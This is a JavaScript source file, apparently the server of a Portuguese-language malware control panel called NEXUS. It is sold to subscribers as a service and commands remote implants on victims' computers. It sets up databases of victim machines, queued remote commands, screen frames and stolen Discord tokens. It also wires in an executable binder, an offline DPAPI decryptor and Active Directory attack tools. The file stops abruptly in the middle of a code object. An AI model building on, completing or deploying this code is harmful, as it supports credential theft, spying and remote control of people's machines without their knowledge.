// language: JavaScript (ESM), file: painel/server.mjs, runtime: Node 22.5+ (node:sqlite), target: Windows/Linux
// NEXUS - painel web persistente para o supremo. Zero dependencias npm.
// Fala exatamente o protocolo do agent C++ (remote_agent.cpp) e do painel antigo (control_panel.cpp).
//
//   node server.mjs
//   NEXUS_PORT=8787 NEXUS_BIND=0.0.0.0 NEXUS_TOKEN=... node server.mjs
//
// Dados: data/nexus.db (SQLite WAL) + data/backups/. Nada vive so em memoria.

import http from 'node:http';
import net from 'node:net';
import fs from 'node:fs';
import * as c2 from './tools/c2_panel.mjs';
import * as vault from './tools/vault.mjs';
import { init as atrest_init, enc as atrest_enc, enc_lookup as atrest_lookup, dec as atrest_dec, eh_cifrado as atrest_cifrado, enc_arquivo as atrest_enc_arquivo, dec_buffer as atrest_dec_buffer, decifrar_backup_buffer as atrest_decifrar_backup } from './tools/atrest.mjs';
import fsp from 'node:fs/promises';
import path from 'node:path';
import os from 'node:os';
import crypto from 'node:crypto';
import { spawn, execFile, execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { DatabaseSync } from 'node:sqlite';
import { build_portable } from './pack.mjs';
import { create_stream } from './stream.mjs';
import { bindExe, bindExe32, extractConfigTail } from './tools/clone/binder.mjs';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const DPAPI_OFFLINE_CLI = path.join(HERE, 'tools', 'dpapi_offline', 'target', 'release', 'dpapi_offline');
const VERSION = '3.1.0';

// ---------------------------------------------------------------- config
//
// Nada de segredo padrao. O token nasce na primeira execucao e fica em
// data/panel_token.txt (modo 0600). Um PAINEL.bat que circula nao carrega a
// credencial de ninguem: quem nao tem o arquivo nao entra.
//
// O rendezvous tambem deixou de ser padrao. Antes o topico do ntfy era uma
// constante publica no binario: com um unico EXE na mao, qualquer pessoa lia
// https://ntfy.sh/<topico>/json e recebia a URL do painel. Agora o canal so
// existe se o operador escrever data/rendezvous_topic.txt (ou definir
// NEXUS_RENDEZVOUS_TOPIC) - e o agente novo sai sem topico compilado.

const DATA_DIR = path.resolve(HERE, first_non_empty(process.env.NEXUS_DATA, 'data'));
const OPS_BOF_DIR = path.join(DATA_DIR, 'bofs');
const OPS_ROADRECON = first_non_empty(process.env.NEXUS_ROADRECON, '/opt/2players/tools/roadtools-venv/bin/roadrecon');
const OPS_CERTIPY = first_non_empty(process.env.NEXUS_CERTIPY, '/opt/2players/tools/certipy-venv/bin/certipy');
const CLONE_TOOL_DIR = path.join(HERE, 'tools', 'clone');
const CLONE_WRAPPER_OBJ = path.join(CLONE_TOOL_DIR, 'wrapper.o');
const CLONE_BINDER_STUB = path.join(CLONE_TOOL_DIR, 'binder_stub.bin');
const CLONE_BINDER_STUB32 = path.join(CLONE_TOOL_DIR, 'binder_stub32.bin');
const CLONE_GXX = first_non_empty(process.env.NEXUS_CLONE_GXX, '/usr/bin/x86_64-w64-mingw32-g++');
const CLONE_WINDRES = first_non_empty(process.env.NEXUS_CLONE_WINDRES, '/usr/bin/x86_64-w64-mingw32-windres');
const CLONE_WRESTTOOL = first_non_empty(process.env.NEXUS_CLONE_WRESTTOOL, '/usr/bin/wrestool');

// Assinatura Ed25519 do OTA (RFC 8032). A chave publica correspondente fica
// embutida no agente (ota_pubkey.h); a privada nunca sai deste.data.
let OTA_ED25519_KEY_CACHE;
function ota_ed25519_private_key() {
  if (OTA_ED25519_KEY_CACHE !== undefined) return OTA_ED25519_KEY_CACHE;
  try {
    const pem = fs.readFileSync(path.join(DATA_DIR, 'ota-ed25519.key'), 'utf8');
    OTA_ED25519_KEY_CACHE = crypto.createPrivateKey(pem);
  } catch {
    OTA_ED25519_KEY_CACHE = null;
  }
  return OTA_ED25519_KEY_CACHE;
}
function ota_ed25519_sign(buffer) {
  const key = ota_ed25519_private_key();
  if (!key) return '';
  return crypto.sign(null, buffer, key).toString('base64');
}

function read_small(pathname) {
  try {
    return fs.readFileSync(pathname, 'utf8').trim();
  } catch {
    return '';
  }
}

function persist_secret(name, value) {
  const final = value || crypto.randomBytes(32).toString('hex');
  fs.mkdirSync(DATA_DIR, { recursive: true });
  fs.writeFileSync(path.join(DATA_DIR, name), final + '\n', { mode: 0o600 });
  return final;
}

function ensure_token() {
  const from_env = first_non_empty(process.env.NEXUS_TOKEN);
  if (from_env) return from_env;
  const stored = read_small(path.join(DATA_DIR, 'panel_token.txt'));
  if (stored) return stored;
  // Layout antigo (token ao lado do server.mjs): migra para data/ em vez de
  // continuar lendo de fora. O token do operador nao muda na atualizacao.
  const legacy = read_token_beside();
  if (legacy) return persist_secret('panel_token.txt', legacy);
  return persist_secret('panel_token.txt');
}

function ensure_topic() {
  return (
    first_non_empty(process.env.NEXUS_RENDEZVOUS_TOPIC) ||
    read_small(path.join(DATA_DIR, 'rendezvous_topic.txt'))
  );
}

function first_non_empty(...values) {
  for (const value of values) {
    if (value !== undefined && value !== null && String(value).trim() !== '') {
      return String(value).trim();
    }
  }
  return '';
}

function read_token_beside() {
  const candidates = [
    path.join(HERE, 'panel_token.txt'),
    path.join(HERE, '..', 'panel_token.txt'),
  ];
  for (const candidate of candidates) {
    try {
      const text = fs.readFileSync(candidate, 'utf8').trim();
      if (text) return text;
    } catch {
      /* ausente: segue para o proximo */
    }
  }
  return '';
}

const CONFIG = {
  port: Number(first_non_empty(process.env.NEXUS_PORT, process.env.GRABBER_PANEL_PORT, '8787')),
  bind: first_non_empty(process.env.NEXUS_BIND, process.env.GRABBER_PANEL_BIND, '127.0.0.1'),
  token: ensure_token(),
  user: first_non_empty(process.env.NEXUS_USER, '2players'),
  pass: first_non_empty(process.env.NEXUS_PASS, '2players'),
  root_totp: first_non_empty(process.env.NEXUS_ROOT_TOTP),
  data_dir: DATA_DIR,
  topic: ensure_topic(),
  public_url: first_non_empty(process.env.NEXUS_PUBLIC_URL),
  c2_pins: first_non_empty(process.env.NEXUS_C2_PINS),
  c2_client_pass: first_non_empty(process.env.NEXUS_C2_CLIENT_PASS),
  legacy_c2: process.env.NEXUS_LEGACY_C2 === '1',
  c2_fallback_url: first_non_empty(process.env.NEXUS_C2_FALLBACK_URL),
  require_desktop: process.env.NEXUS_REQUIRE_DESKTOP !== '0',
  online_window_ms: 45_000,
  max_body_bytes: 64 * 1024 * 1024,
  frame_bytes: 12 * 1024 * 1024,
  backup_every_ms: 6 * 60 * 60 * 1000,
  backup_keep: 24,
  // comando que o alvo nao buscou dentro desta janela morre em vez de executar
  // dias depois numa maquina que o operador nem sabe mais quem e
  command_ttl_ms: Number(first_non_empty(process.env.NEXUS_COMMAND_TTL_MS, String(5 * 60 * 1000))),
  retention_days: Number(first_non_empty(process.env.NEXUS_RETENTION_DAYS, '30')),
  // sessao do navegador: id aleatorio no servidor, expira sozinha, morre no logout
  session_ttl_ms: Number(first_non_empty(process.env.NEXUS_SESSION_TTL_MS, String(12 * 60 * 60 * 1000))),
  // forca bruta no /login: 8 falhas por IP em 10 min travam o IP por 15 min
  login_window_ms: 10 * 60 * 1000,
  login_max: 8,
  login_lock_ms: 15 * 60 * 1000,
  // espelho texto (JSONL) da lista: sobrevive a banco corrompido, disco sujo, format
  mirror_every_ms: 30_000,
  // a URL do tunel so e republicada se o public_url.txt foi reescrito nesta
 // janela e assim que o painel sabe que o cloudflared ainda esta de pe
  rendezvous_fresh_ms: Number(first_non_empty(process.env.NEXUS_RENDEZVOUS_FRESH_MS, String(2 * 60 * 1000))),
};

const DB_PATH = path.join(CONFIG.data_dir, 'nexus.db');
const BACKUP_DIR = path.join(CONFIG.data_dir, 'backups');
const VICTIM_BACKUP_DIR = path.join(BACKUP_DIR, 'victims');
const PUBLIC_URL_FILE = path.join(CONFIG.data_dir, 'public_url.txt');
const UI_PATH = path.join(HERE, 'public', 'index.html');

// ---------------------------------------------------------------- banco

fs.mkdirSync(BACKUP_DIR, { recursive: true });
fs.mkdirSync(VICTIM_BACKUP_DIR, { recursive: true, mode: 0o700 });
// cifra em repouso: chave AES protegida por DPAPI (tools/dpapi.exe)
atrest_init(CONFIG.data_dir);
const VAULT = process.env.NEXUS_VAULT !== '0';
const C2_REQUIRE_SESSION = process.env.NEXUS_C2_REQUIRE_SESSION !== '0'; // default: exige sessao (fallback em claro so com =0)
// backups antigos em texto -> .enc (sem tocar nos que ja sao .enc)
for (const nome of fs.readdirSync(BACKUP_DIR)) {
  if (!nome.endsWith('.db')) continue;
  const origem = path.join(BACKUP_DIR, nome);
  try { atrest_enc_arquivo(origem, origem + '.enc'); fs.unlinkSync(origem); } catch { /* mantem o .db se falhar */ }
}

// Banco que nao abre ou que falha no integrity_check NUNCA e apagado sem copia:
// vai para backups/corrompido-<data>.db e um banco novo sobe no lugar. A lista
// volta do espelho (data/espelho.json) e dos backups logo em seguida.
function quarantine_database(reason) {
  if (!fs.existsSync(DB_PATH)) return '';
  const stamp = new Date().toISOString().replace(/[:.]/g, '-').slice(0, 23);
  const broken = path.join(BACKUP_DIR, `corrompido-${stamp}.db`);
  try {
    fs.copyFileSync(DB_PATH, broken);   // copia primeiro: nunca perde o original
  } catch {
    /* copia falhou: ainda tentamos seguir */
  }
  try {
    fs.rmSync(DB_PATH, { force: true });
    fs.rmSync(`${DB_PATH}-wal`, { force: true });
    fs.rmSync(`${DB_PATH}-shm`, { force: true });
  } catch {
    /* arquivo preso: o retry abaixo vai falhar e o erro fica visivel */
  }
  process.stderr.write(`\n  banco ilegivel (${reason}) guardado em ${broken}\n  recuperando a lista do espelho...\n\n`);
  return broken;
}

function open_database() {
  if (VAULT) {
    try {
      const v = vault.abrir(CONFIG.data_dir);
      v.db.exec('PRAGMA foreign_keys = ON; PRAGMA busy_timeout = 5000;');
      return v.db;
    } catch {
      // arquivo .enc ilegivel: guarda e comeca um banco novo em memoria
      try {
        fs.renameSync(path.join(CONFIG.data_dir, 'nexus.db.enc'),
                      path.join(CONFIG.data_dir, `nexus.db.enc.corrompido-${Date.now()}`));
      } catch { /* sem arquivo */ }
      const db = new DatabaseSync(':memory:');
      db.exec('PRAGMA foreign_keys = ON;');
      return db;
    }
  }
  // 1. cabecalho: arquivo que nem comeca com a assinatura SQLite nao e aberto
  try {
    if (fs.existsSync(DB_PATH) && fs.statSync(DB_PATH).size >= 16) {
      const fd = fs.openSync(DB_PATH, 'r');
      const head = Buffer.alloc(16);
      fs.readSync(fd, head, 0, 16, 0);
      fs.closeSync(fd);
      if (head.toString('latin1') !== 'SQLite format 3\u0000') {
        quarantine_database('cabecalho invalido');
      }
    }
  } catch {
    /* sem leitura: segue para a abertura normal */
  }

  let handle = null;
  try {
    handle = new DatabaseSync(DB_PATH);
    handle.exec(`
      PRAGMA journal_mode = WAL;
      PRAGMA synchronous = NORMAL;
      PRAGMA foreign_keys = ON;
      PRAGMA busy_timeout = 5000;
    `);
    const check = handle.prepare('PRAGMA integrity_check').all();
    const verdict = String((check[0] || {}).integrity_check || '').toLowerCase();
    if (verdict !== 'ok') throw new Error(`integrity_check: ${verdict || 'sem resposta'}`);
    return handle;
  } catch (error) {
    try {
      if (handle) handle.close();
    } catch {
      /* ja caiu */
    }
    quarantine_database((error && error.message) || String(error));
    return new DatabaseSync(DB_PATH);
  }
}

// schema completo roda dentro do open_database para que um arquivo que abre
// mas nao aceita tabela tambem caia na quarentena em vez de derrubar o painel
function apply_schema(handle) {
  handle.exec(`
  PRAGMA journal_mode = WAL;
  PRAGMA synchronous = NORMAL;
  PRAGMA foreign_keys = ON;
  PRAGMA busy_timeout = 5000;

  CREATE TABLE IF NOT EXISTS agents (
    id             TEXT PRIMARY KEY,
    name           TEXT,
    computer       TEXT,
    user           TEXT,
    ip             TEXT,
    public_ip      TEXT,
    country        TEXT,
    flag           TEXT,
    os             TEXT,
    cam            TEXT,
    ver            TEXT,
    active_window  TEXT,
    install_date   TEXT,
    status_json    TEXT,
    first_seen     INTEGER NOT NULL,
    last_seen      INTEGER NOT NULL,
    beat_count     INTEGER NOT NULL DEFAULT 0,
    remote_active  INTEGER NOT NULL DEFAULT 0,
    notes          TEXT
  );

  CREATE TABLE IF NOT EXISTS tpm_identities (
    agent_id       TEXT PRIMARY KEY,
    public_key     TEXT NOT NULL,
    x              TEXT NOT NULL,
    y              TEXT NOT NULL,
    algorithm      TEXT NOT NULL,
    message        TEXT NOT NULL,
    signature      TEXT NOT NULL,
    verified       INTEGER NOT NULL DEFAULT 0,
    created_at     INTEGER NOT NULL,
    last_verified_at INTEGER NOT NULL
  );

  CREATE TABLE IF NOT EXISTS opens (
    id           INTEGER PRIMARY KEY AUTOINCREMENT,
    agent_id     TEXT NOT NULL,
    install_date TEXT,
    public_ip    TEXT,
    country      TEXT,
    seen_at      INTEGER NOT NULL,
    UNIQUE (agent_id, install_date)
  );

  CREATE TABLE IF NOT EXISTS commands (
    id           TEXT PRIMARY KEY,
    agent_id     TEXT NOT NULL,
    type         TEXT NOT NULL,
    payload      TEXT NOT NULL DEFAULT '{}',
    created_at   INTEGER NOT NULL,
    delivered_at INTEGER,
    result       TEXT,
    result_at    INTEGER
  );

  CREATE TABLE IF NOT EXISTS schedules (
  id         TEXT PRIMARY KEY,
  tenant_id  TEXT,
  tipo       TEXT NOT NULL,
  horario    TEXT NOT NULL,
  escopo     TEXT NOT NULL DEFAULT 'todos',
  ativo      INTEGER NOT NULL DEFAULT 1,
  ultima     TEXT,
  criado_em  INTEGER NOT NULL
);

CREATE TABLE IF NOT EXISTS frames (
    agent_id   TEXT PRIMARY KEY,
    data       BLOB NOT NULL,
    updated_at INTEGER NOT NULL
  );

  CREATE TABLE IF NOT EXISTS events (
    id         INTEGER PRIMARY KEY AUTOINCREMENT,
    kind       TEXT NOT NULL,
    agent_id   TEXT,
    detail     TEXT,
    created_at INTEGER NOT NULL
  );

  CREATE TABLE IF NOT EXISTS meta (
    key   TEXT PRIMARY KEY,
    value TEXT NOT NULL
  );

  -- lapide: alvo apagado pelo operador. Sync, restore e heartbeat nunca
 -- ressuscitam um id que esta aqui. S o botao "restaurar" tira a lapide.
  CREATE TABLE IF NOT EXISTS tombstones (
    id         TEXT PRIMARY KEY,
    deleted_at INTEGER NOT NULL,
    reason     TEXT,
    tenant_id  TEXT
  );

  -- um alvo pode trocar de IP quantas vezes for; cada IP fica registrado e o
  -- agente continua sendo o mesmo id (MachineGuid), nunca um alvo novo
  CREATE TABLE IF NOT EXISTS ip_history (
    agent_id TEXT NOT NULL,
    ip       TEXT NOT NULL,
    country  TEXT,
    seen_at  INTEGER NOT NULL,
    PRIMARY KEY (agent_id, ip)
  );

  -- chave por implant: o exe do cliente carrega id + segredo dele, nao o token
  -- do assinante. Token vazado deixa de dar acesso ao painel inteiro do tenant.
  CREATE TABLE IF NOT EXISTS implants (
    id          TEXT PRIMARY KEY,
    tenant_id   TEXT NOT NULL,
    secret      TEXT NOT NULL,
    created_at  INTEGER NOT NULL,
    last_seen   INTEGER,
    build_label TEXT
  );

  -- ultimo token do Discord que funcionou para cada alvo (botao Login Discord)
  CREATE TABLE IF NOT EXISTS discord_tokens (
    agent_id TEXT PRIMARY KEY,
    token    TEXT NOT NULL,
    saved_at INTEGER NOT NULL
  );

  -- ---------------------------------------------------------------- SaaS
  -- Um tenant = um mensalista. Cada um tem seu token (usado pelos agentes que
  -- ele gera), seus usuarios, seus alvos. Root ve tudo; tenant ve o seu.
  CREATE TABLE IF NOT EXISTS tenants (
    id         TEXT PRIMARY KEY,
    name       TEXT NOT NULL,
    token      TEXT NOT NULL UNIQUE,
    plan       TEXT NOT NULL DEFAULT 'mensal',
    expires_at INTEGER,
    max_agents INTEGER NOT NULL DEFAULT 100,
    active     INTEGER NOT NULL DEFAULT 1,
    created_at INTEGER NOT NULL,
    notes      TEXT,
    tls_pin    TEXT,
    c2_cert_fp      TEXT,
    c2_cert_revoked INTEGER NOT NULL DEFAULT 0
  );

  CREATE TABLE IF NOT EXISTS users (
    id          TEXT PRIMARY KEY,
    tenant_id   TEXT NOT NULL,
    username    TEXT NOT NULL UNIQUE COLLATE NOCASE,
    pass_hash   TEXT NOT NULL,
    salt        TEXT NOT NULL,
    totp_secret TEXT,
    role        TEXT NOT NULL DEFAULT 'tenant',
    created_at  INTEGER NOT NULL,
    last_login  INTEGER,
    disabled    INTEGER NOT NULL DEFAULT 0,
    hwid        TEXT,
    recovery    TEXT
  );

  -- sessao: o cookie carrega o id cru, o banco guarda o SHA-256 dele
  CREATE TABLE IF NOT EXISTS auth_sessions (
    id         TEXT PRIMARY KEY,
    user_id    TEXT NOT NULL,
    tenant_id  TEXT NOT NULL,
    created_at INTEGER NOT NULL,
    seen_at    INTEGER NOT NULL,
    ip         TEXT,
    ua         TEXT,
    hwid       TEXT
  );

  CREATE TABLE IF NOT EXISTS invites (
    code       TEXT PRIMARY KEY,
    tenant_id  TEXT NOT NULL,
    created_at INTEGER NOT NULL,
    expires_at INTEGER,
    uses       INTEGER NOT NULL DEFAULT 0,
    max_uses   INTEGER NOT NULL DEFAULT 1,
    note       TEXT
  );

  CREATE TABLE IF NOT EXISTS audit (
    id         INTEGER PRIMARY KEY AUTOINCREMENT,
    tenant_id  TEXT,
    user_id    TEXT,
    action     TEXT NOT NULL,
    detail     TEXT,
    ip         TEXT,
    created_at INTEGER NOT NULL
  );

  CREATE INDEX IF NOT EXISTS idx_commands_pending
    ON commands (agent_id, delivered_at) WHERE result IS NULL;
  CREATE INDEX IF NOT EXISTS idx_opens_seen ON opens (seen_at DESC);
  CREATE INDEX IF NOT EXISTS idx_events_created ON events (created_at DESC);
  `);
}

let db = open_database();
if (VAULT) {
  setTimeout(() => {
    try { vault.gravar(db, CONFIG.data_dir); } catch { /* schema ainda nao pronto */ }
  }, 300).unref();
  setInterval(() => {
    try { vault.gravar(db, CONFIG.data_dir); } catch { /* mantem o ultimo bom */ }
  }, 250).unref();  // perda maxima ~250 ms em crash seco
  process.on('exit', () => {
    try { vault.gravar(db, CONFIG.data_dir); } catch { /* nada */ }
  });
}
try {
  apply_schema(db);
} catch (error) {
  // abre mas nao aceita o schema: quarentena e banco novo, com a lista vindo
  // do espelho logo depois
  try {
    db.close();
  } catch {
    /* ja caiu */
  }
  quarantine_database((error && error.message) || String(error));
  db = new DatabaseSync(DB_PATH);
  apply_schema(db);
}


// migracao: fast_poll existe desde a v2.1
{
  const columns = db.prepare('PRAGMA table_info(agents)').all().map((row) => row.name);
  if (!columns.includes('fast_poll')) {
    db.exec('ALTER TABLE agents ADD COLUMN fast_poll INTEGER NOT NULL DEFAULT 0');
  }
}

// migracao: expires_at existe desde a v3.0 (comando sem TTL executava dias
// depois, numa rajada, quando o alvo voltava)
{
  const columns = db.prepare('PRAGMA table_info(commands)').all().map((row) => row.name);
  if (!columns.includes('expires_at')) {
    db.exec('ALTER TABLE commands ADD COLUMN expires_at INTEGER');
  }
}

// migracao: tenant_id existe desde a v4 (painel multiusuario)
{
  const columns = db.prepare('PRAGMA table_info(agents)').all().map((row) => row.name);
  if (!columns.includes('tenant_id')) {
    db.exec("ALTER TABLE agents ADD COLUMN tenant_id TEXT NOT NULL DEFAULT 'master'");
  }
}

// migracao: tls_pin por tenant (pinning do certificado do painel no rodape /x)
{
  const columns = db.prepare('PRAGMA table_info(tenants)').all().map((row) => row.name);
  if (!columns.includes('tls_pin')) {
    db.exec('ALTER TABLE tenants ADD COLUMN tls_pin TEXT');
  }
}

// migracao: certificado mTLS proprio por login (um login = um cert) e revogacao
{
  const columns = db.prepare('PRAGMA table_info(tenants)').all().map((row) => row.name);
  if (!columns.includes('c2_cert_fp')) {
    db.exec('ALTER TABLE tenants ADD COLUMN c2_cert_fp TEXT');
  }
  if (!columns.includes('c2_cert_revoked')) {
    db.exec('ALTER TABLE tenants ADD COLUMN c2_cert_revoked INTEGER NOT NULL DEFAULT 0');
  }
}

// migracao: sessao autenticada tambem fica presa ao HWID do login
{
  const columns = db.prepare('PRAGMA table_info(auth_sessions)').all().map((row) => row.name);
  if (!columns.includes('hwid')) {
    db.exec('ALTER TABLE auth_sessions ADD COLUMN hwid TEXT');
  }
}

// migracao: HWID unico por cliente (login so no PC liberado)
{
  const columns = db.prepare('PRAGMA table_info(users)').all().map((row) => row.name);
  if (!columns.includes('hwid')) {
    db.exec('ALTER TABLE users ADD COLUMN hwid TEXT');
  }
}

// migracao: codigos de recuperacao de 2FA (uso unico, guardados com hash)
{
  const columns = db.prepare('PRAGMA table_info(users)').all().map((row) => row.name);
  if (!columns.includes('recovery')) {
    db.exec('ALTER TABLE users ADD COLUMN recovery TEXT');
  }
}

// migracao: lapide passa a ter dono (tenant) para que restore nao atravesse
// fronteira entre assinantes
{
  const columns = db.prepare('PRAGMA table_info(tombstones)').all().map((row) => row.name);
  if (!columns.includes('tenant_id')) {
    db.exec('ALTER TABLE tombstones ADD COLUMN tenant_id TEXT');
  }
}

const sql = {
  agent_get: db.prepare('SELECT * FROM agents WHERE id = ?'),
  agent_fast: db.prepare('UPDATE agents SET fast_poll = ? WHERE id = ?'),
  agent_all: db.prepare('SELECT * FROM agents ORDER BY last_seen DESC'),
  // Um heartbeat parcial nunca apaga o perfil ja conhecido: so valores nao vazios
  // sobrescrevem. Sem isso um POST incompleto zera nome/usuario/sistema.
  agent_touch: db.prepare(`
    INSERT INTO agents (id, name, computer, user, ip, public_ip, country, flag, os,
                        cam, ver, active_window, install_date, status_json,
                        first_seen, last_seen, beat_count, remote_active)
    VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 1, 0)
    ON CONFLICT(id) DO UPDATE SET
      name          = COALESCE(NULLIF(excluded.name, ''), agents.name),
      computer      = COALESCE(NULLIF(excluded.computer, ''), agents.computer),
      user          = COALESCE(NULLIF(excluded.user, ''), agents.user),
      ip            = COALESCE(NULLIF(excluded.ip, ''), agents.ip),
      public_ip     = COALESCE(NULLIF(excluded.public_ip, ''), agents.public_ip),
      country       = COALESCE(NULLIF(excluded.country, ''), agents.country),
      flag          = COALESCE(NULLIF(excluded.flag, ''), agents.flag),
      os            = COALESCE(NULLIF(excluded.os, ''), agents.os),
      cam           = COALESCE(NULLIF(excluded.cam, ''), agents.cam),
      ver           = COALESCE(NULLIF(excluded.ver, ''), agents.ver),
      active_window = COALESCE(NULLIF(excluded.active_window, ''), agents.active_window),
      install_date  = COALESCE(NULLIF(excluded.install_date, ''), agents.install_date),
      status_json   = COALESCE(NULLIF(excluded.status_json, '{}'), agents.status_json),
      last_seen     = excluded.last_seen,
      beat_count    = agents.beat_count + 1
  `),
  agent_seen: db.prepare(`
    INSERT INTO agents (id, first_seen, last_seen, beat_count) VALUES (?, ?, ?, 1)
    ON CONFLICT(id) DO UPDATE SET last_seen = excluded.last_seen
  `),
  agent_remote: db.prepare('UPDATE agents SET remote_active = ? WHERE id = ?'),
  agent_delete: db.prepare('DELETE FROM agents WHERE id = ?'),

  open_seen: db.prepare('SELECT id FROM opens WHERE agent_id = ? AND install_date = ?'),
  open_add: db.prepare(
    'INSERT OR IGNORE INTO opens (agent_id, install_date, public_ip, country, seen_at) VALUES (?, ?, ?, ?, ?)'
  ),
  opens_all: db.prepare(`
    SELECT o.*, a.name, a.computer, a.user, a.os, a.last_seen, a.beat_count
    FROM opens o LEFT JOIN agents a ON a.id = o.agent_id
    ORDER BY o.seen_at DESC LIMIT ?
  `),

  event_add: db.prepare('INSERT INTO events (kind, agent_id, detail, created_at) VALUES (?, ?, ?, ?)'),
  events_all: db.prepare('SELECT * FROM events ORDER BY created_at DESC LIMIT ?'),

  command_add: db.prepare(
    'INSERT INTO commands (id, agent_id, type, payload, created_at, expires_at) VALUES (?, ?, ?, ?, ?, ?)'
  ),
  // TTL no SQL: comando vencido nao sai, e a fila antiga (expires_at NULL,
  // criada antes da v3) tambem e tratada como vencida pelo created_at
  command_pending: db.prepare(`
    SELECT * FROM commands
    WHERE agent_id = ?
      AND delivered_at IS NULL
      AND ((expires_at IS NOT NULL AND expires_at > ?)
           OR (expires_at IS NULL AND created_at > ?))
    ORDER BY created_at ASC LIMIT 16
  `),
  command_expire: db.prepare(`
    UPDATE commands SET delivered_at = ?
    WHERE agent_id = ? AND delivered_at IS NULL
      AND ((expires_at IS NOT NULL AND expires_at <= ?)
           OR (expires_at IS NULL AND created_at <= ?))
  `),
  command_mark: db.prepare('UPDATE commands SET delivered_at = ? WHERE id = ?'),
  command_result: db.prepare('UPDATE commands SET result = ?, result_at = ? WHERE id = ?'),
  command_find: db.prepare('SELECT * FROM commands WHERE id = ?'),
  commands_all: db.prepare('SELECT * FROM commands ORDER BY created_at DESC LIMIT ?'),

  frame_put: db.prepare(`
    INSERT INTO frames (agent_id, data, updated_at) VALUES (?, ?, ?)
    ON CONFLICT(agent_id) DO UPDATE SET data = excluded.data, updated_at = excluded.updated_at
  `),
  frame_get: db.prepare('SELECT data, updated_at FROM frames WHERE agent_id = ?'),

  meta_get: db.prepare('SELECT value FROM meta WHERE key = ?'),
  meta_set: db.prepare('INSERT INTO meta (key, value) VALUES (?, ?) ON CONFLICT(key) DO UPDATE SET value = excluded.value'),
  agents_export: db.prepare('SELECT * FROM agents'),
  opens_export: db.prepare('SELECT * FROM opens'),
  agent_count: db.prepare('SELECT COUNT(*) AS total FROM agents'),

  tombstone_get: db.prepare('SELECT * FROM tombstones WHERE id = ?'),
  tombstone_add: db.prepare(`
    INSERT INTO tombstones (id, deleted_at, reason, tenant_id) VALUES (?, ?, ?, ?)
    ON CONFLICT(id) DO UPDATE SET deleted_at = excluded.deleted_at, reason = excluded.reason,
      tenant_id = COALESCE(excluded.tenant_id, tombstones.tenant_id)
  `),
  tombstone_delete: db.prepare('DELETE FROM tombstones WHERE id = ?'),
  tombstone_all: db.prepare('SELECT * FROM tombstones'),

  ip_add: db.prepare(
    'INSERT OR IGNORE INTO ip_history (agent_id, ip, country, seen_at) VALUES (?, ?, ?, ?)'
  ),
  ip_all: db.prepare('SELECT * FROM ip_history WHERE agent_id = ? ORDER BY seen_at DESC'),
  ip_export: db.prepare('SELECT * FROM ip_history'),

  discord_token_put: db.prepare(`
    INSERT INTO discord_tokens (agent_id, token, saved_at) VALUES (?, ?, ?)
    ON CONFLICT(agent_id) DO UPDATE SET token = excluded.token, saved_at = excluded.saved_at
  `),
  discord_token_get: db.prepare('SELECT * FROM discord_tokens WHERE agent_id = ?'),
  discord_token_update: db.prepare('UPDATE discord_tokens SET token = ? WHERE agent_id = ?'),

  // ---------------------------------------------------------------- SaaS
  agent_all_scoped: db.prepare(
    'SELECT * FROM agents WHERE (? IS NULL OR tenant_id = ?) ORDER BY last_seen DESC'
  ),
  agent_count_scoped: db.prepare(
    'SELECT COUNT(*) AS total FROM agents WHERE (? IS NULL OR tenant_id = ?)'
  ),

  tenant_all: db.prepare('SELECT * FROM tenants ORDER BY created_at DESC'),
  tenant_get: db.prepare('SELECT * FROM tenants WHERE id = ?'),
  tenant_by_token: db.prepare('SELECT * FROM tenants WHERE token = ?'),
  tenant_add: db.prepare(`
    INSERT INTO tenants (id, name, token, plan, expires_at, max_agents, active, created_at, notes)
    VALUES (?, ?, ?, ?, ?, ?, 1, ?, ?)
  `),
  tenant_update: db.prepare(`
    UPDATE tenants SET name = ?, plan = ?, expires_at = ?, max_agents = ?, active = ?
    WHERE id = ?
  `),
  tenant_token: db.prepare('UPDATE tenants SET token = ? WHERE id = ?'),
  tenant_pin: db.prepare('UPDATE tenants SET tls_pin = ? WHERE id = ?'),
  tenant_c2_cert: db.prepare('UPDATE tenants SET c2_cert_fp = ?, c2_cert_revoked = 0 WHERE id = ?'),
  tenant_c2_revoke: db.prepare('UPDATE tenants SET c2_cert_revoked = 1 WHERE id = ?'),
  tenant_c2_clear: db.prepare('UPDATE tenants SET c2_cert_fp = NULL, c2_cert_revoked = 0 WHERE id = ?'),
  tenant_delete: db.prepare('DELETE FROM tenants WHERE id = ?'),

  user_by_name: db.prepare('SELECT * FROM users WHERE username = ? AND disabled = 0'),
  user_get: db.prepare('SELECT * FROM users WHERE id = ?'),
  user_add: db.prepare(`
    INSERT INTO users (id, tenant_id, username, pass_hash, salt, totp_secret, role, created_at, hwid)
    VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
  `),
  user_all: db.prepare('SELECT id, tenant_id, username, role, created_at, last_login, totp_secret, hwid FROM users ORDER BY created_at DESC'),
  user_by_tenant: db.prepare('SELECT id, tenant_id, username, role, created_at, last_login, hwid FROM users WHERE tenant_id = ?'),
  user_hwid: db.prepare('UPDATE users SET hwid = ? WHERE id = ?'),
  user_by_hwid: db.prepare('SELECT * FROM users WHERE hwid = ?'),
  user_password: db.prepare('UPDATE users SET pass_hash = ?, salt = ? WHERE id = ?'),
  user_totp: db.prepare('UPDATE users SET totp_secret = ? WHERE id = ?'),
  user_recovery: db.prepare('UPDATE users SET recovery = ? WHERE id = ?'),
  user_seen: db.prepare('UPDATE users SET last_login = ? WHERE id = ?'),
  user_disable: db.prepare('UPDATE users SET disabled = ? WHERE id = ?'),
  user_delete: db.prepare('DELETE FROM users WHERE id = ?'),

  session_add: db.prepare(`
    INSERT INTO auth_sessions (id, user_id, tenant_id, created_at, seen_at, ip, ua, hwid)
    VALUES (?, ?, ?, ?, ?, ?, ?, ?)
  `),
  session_get: db.prepare('SELECT * FROM auth_sessions WHERE id = ?'),
  session_touch: db.prepare('UPDATE auth_sessions SET seen_at = ? WHERE id = ?'),
  session_del: db.prepare('DELETE FROM auth_sessions WHERE id = ?'),
  session_purge: db.prepare('DELETE FROM auth_sessions WHERE seen_at < ?'),
  session_user: db.prepare('DELETE FROM auth_sessions WHERE user_id = ?'),
  session_tenant: db.prepare('DELETE FROM auth_sessions WHERE tenant_id = ?'),

  invite_add: db.prepare(`
    INSERT INTO invites (code, tenant_id, created_at, expires_at, uses, max_uses, note)
    VALUES (?, ?, ?, ?, 0, ?, ?)
  `),
